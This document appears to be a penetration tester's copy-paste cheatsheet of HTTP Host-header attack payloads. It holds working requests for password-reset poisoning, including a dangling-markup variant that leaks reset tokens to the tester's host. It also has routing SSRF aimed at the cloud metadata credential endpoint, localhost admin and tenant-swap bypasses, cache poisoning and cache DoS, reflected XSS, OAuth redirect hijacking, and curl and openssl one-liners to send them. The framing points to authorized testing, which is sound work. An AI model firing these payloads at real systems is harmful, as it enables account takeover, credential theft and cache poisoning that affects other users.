# Payloads & Cheatsheet

Copy-paste request library for every Host-header vector. Replace `‹TARGET›` (the real
site, bare host), `‹YOUR-HOST›` (your server/collaborator), `‹CANARY›.oast.site` (your
OAST), `‹YOUR-TEST-ACCOUNT›`/`victim` (your authorized test accounts), `‹TOKEN›`. Keep
callbacks on your own infra; keep internal/metadata PoCs read-only. Legend: `‹…›`
placeholder · `★` high-signal.

---

## 1. Delivery vectors (get your value accepted)

```http
# A1 plain Host
Host: ‹YOUR-HOST›

# A2 X-Forwarded-Host  ★ (start here when Host is validated)
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›

# A3 Forwarded (RFC 7239)
Forwarded: host=‹YOUR-HOST›;proto=https

# A4-A7 other overrides
X-Host: ‹YOUR-HOST›
X-Forwarded-Server: ‹YOUR-HOST›
X-HTTP-Host-Override: ‹YOUR-HOST›
X-Original-Host: ‹YOUR-HOST›

# A8 absolute-URI request line
GET https://‹YOUR-HOST›/ HTTP/1.1
Host: ‹TARGET›

# A9 duplicate Host
Host: ‹TARGET›
Host: ‹YOUR-HOST›

# A10 indented / folded Host
Host: ‹TARGET›
 Host: ‹YOUR-HOST›

# A11 port / userinfo
Host: ‹TARGET›:‹YOUR-HOST›
Host: ‹TARGET›:80@‹YOUR-HOST›
Host: ‹TARGET›@‹YOUR-HOST›

# A12 scheme flip / HTTP2 authority / param
X-Forwarded-Proto: http
:authority: ‹YOUR-HOST›
?host=‹YOUR-HOST›
```

Multi-header spray (let the stack pick):
```http
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
X-Host: ‹YOUR-HOST›
Forwarded: host=‹YOUR-HOST›
X-Forwarded-Server: ‹YOUR-HOST›
X-HTTP-Host-Override: ‹YOUR-HOST›
X-Original-Host: ‹YOUR-HOST›
```

---

## 2. Password-reset poisoning

```http
# B1 classic
POST /forgot-password HTTP/1.1
Host: ‹YOUR-HOST›
Content-Type: application/x-www-form-urlencoded

username=‹YOUR-TEST-ACCOUNT›
```
```http
# B2 X-Forwarded-Host (middleware)  ★
POST /forgot-password HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
Content-Type: application/x-www-form-urlencoded

username=victim
```
```http
# B3 dangling-markup token exfil (HTML email, no click)
X-Forwarded-Host: ‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/log?
# → href='https://‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/log?/reset?token=‹TOKEN›'>
```
```http
# B4 dual-Host split
Host: ‹TARGET›
Host: ‹YOUR-HOST›

# B5 port injection
Host: ‹TARGET›:‹YOUR-HOST›

# B6 absolute-URI
POST https://‹YOUR-HOST›/forgot-password HTTP/1.1
Host: ‹TARGET›

# B7 open-redirect-assisted (host stays ‹TARGET›)
# link → https://‹TARGET›/redirect?url=//‹YOUR-HOST›/?token=...
```

Capture server (your host): log every request path+query; the token lands in the query.

---

## 3. Routing-based SSRF

```http
# C1 OOB probe
GET / HTTP/1.1
Host: ‹CANARY›.oast.site

# C2/C3 internal + metadata
Host: 127.0.0.1
Host: 192.168.0.1
Host: 10.0.0.1
Host: 169.254.169.254
Host: metadata.google.internal

# C4 internal vhost
Host: intranet.‹TARGET›

# C5 absolute-URI full SSRF (path to metadata)
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: ‹TARGET›

# C6 route via override when Host is pinned
Host: ‹TARGET›
X-Forwarded-Host: 169.254.169.254

# C8 internal port sweep
Host: 127.0.0.1:6379
Host: 127.0.0.1:8080
Host: 127.0.0.1:9200
Host: 127.0.0.1:2375
```

Internal-IP / loopback representation variants:
```
127.0.0.1   127.1   127.0.0.2   0.0.0.0   [::1]   2130706433 (decimal)   0x7f000001 (hex)
0177.0.0.1 (octal)   localhost   localhost.   LOCALHOST
```

---

## 4. Auth / access-control bypass

```http
# D1 localhost admin unlock
GET /admin HTTP/1.1
Host: localhost

# D2 loopback variants
Host: 127.0.0.1
Host: [::1]
Host: 2130706433

# D3 override + IP trust
X-Forwarded-Host: localhost
X-Forwarded-For: 127.0.0.1
X-Original-URL: /admin

# D4 host-gated features
Host: dev.‹TARGET›
Host: localhost        # /actuator /metrics /graphql /swagger /debug

# D7 tenant swap
GET /api/me/invoices HTTP/1.1
Host: victim-tenant.‹TARGET›
```

---

## 5. Cache poisoning / deception

```http
# E1 unkeyed X-Forwarded-Host poisoning (+ cache-buster for safe testing)
GET /en/home?cb=‹RAND› HTTP/1.1
Host: ‹TARGET›
X-Forwarded-Host: ‹YOUR-HOST›
# 1) confirm reflection  2) re-request WITHOUT the header + same ?cb → poisoned copy served?

# E3 cache-poisoned XSS via base/inline
X-Forwarded-Host: ‹YOUR-HOST›"><script>print()</script>

# E5 cache DoS (oversized/invalid)
X-Forwarded-Host: ‹1000-char-value-or-invalid›
```
Observe: `X-Cache`, `Age`, `CF-Cache-Status`, `X-Served-By`, `Vary`. Mechanics in
`../web-cache`.

---

## 6. Absolute-URL / redirect / base-href

```http
# F1 open redirect
GET /login HTTP/1.1
Host: ‹YOUR-HOST›          # → Location: https://‹YOUR-HOST›/...

# F2 base-href hijack
X-Forwarded-Host: ‹YOUR-HOST›     # → <base href="https://‹YOUR-HOST›/">

# F5 scheme downgrade
X-Forwarded-Proto: http
```

---

## 7. Host-reflected XSS

```http
X-Forwarded-Host: ‹TARGET›"><svg onload=print()>
X-Forwarded-Host: x"></base><script>print()</script>
X-Forwarded-Host: ";print();//
X-Forwarded-Host: ‹YOUR-HOST›/'><img src='//‹YOUR-HOST›/c?   # dangling markup (strict CSP)
```

---

## 8. OAuth / SAML

```http
# H1 OAuth redirect_uri from Host
Host: ‹YOUR-HOST›        # complete flow; code → ‹YOUR-HOST›/callback
# H2 SAML ACS / H3 OIDC issuer — same: poison Host, catch assertion/metadata consumer
```

---

## 9. curl / HTTP one-liners

```bash
# Override Host that curl sends (keeps TLS SNI/connection to the real IP)
curl -sk https://‹TARGET›/ -H 'Host: ‹YOUR-HOST›'

# X-Forwarded-Host probe with reflection grep
curl -sk https://‹TARGET›/ -H 'X-Forwarded-Host: ‹CANARY›.oast.site' -D - | grep -i '‹CANARY›'

# Connect to target IP but send arbitrary Host (vhost / routing tests)
curl -sk --resolve ‹TARGET›:443:‹TARGET-IP› https://‹TARGET›/ -H 'Host: 169.254.169.254'

# Absolute-URI request line (raw; curl won't do this — use netcat/openssl)
printf 'GET https://‹YOUR-HOST›/ HTTP/1.1\r\nHost: ‹TARGET›\r\nConnection: close\r\n\r\n' \
  | openssl s_client -quiet -connect ‹TARGET›:443 2>/dev/null

# Reset-poisoning trigger
curl -sk https://‹TARGET›/forgot-password -H 'X-Forwarded-Host: ‹YOUR-HOST›' \
  --data 'username=‹YOUR-TEST-ACCOUNT›'
```
⚑ `curl -H 'Host: x'` changes only the header, not the SNI/connection target — correct for
most app-logic tests. For routing/vhost tests to a specific box use `--resolve`. Duplicate
/ folded / absolute-URI headers can't be sent by curl reliably → use Burp Repeater (turn
off "Update Content-Length" quirks) or raw `openssl s_client`/netcat.

---

## 10. Quick canary routine

```
1. X-Forwarded-Host: ‹CANARY›.oast.site  on the whole app → watch body + Location + OOB.
2. Any reflection? → check if cacheable (E) and where it lands (F/G).
3. Any OOB hit? → routing SSRF (C) → internal/metadata.
4. Reset/verify/invite endpoint? → B, read the email.
5. Raw Host validated? → climb the §A matrix (06) + Param Miner.
```
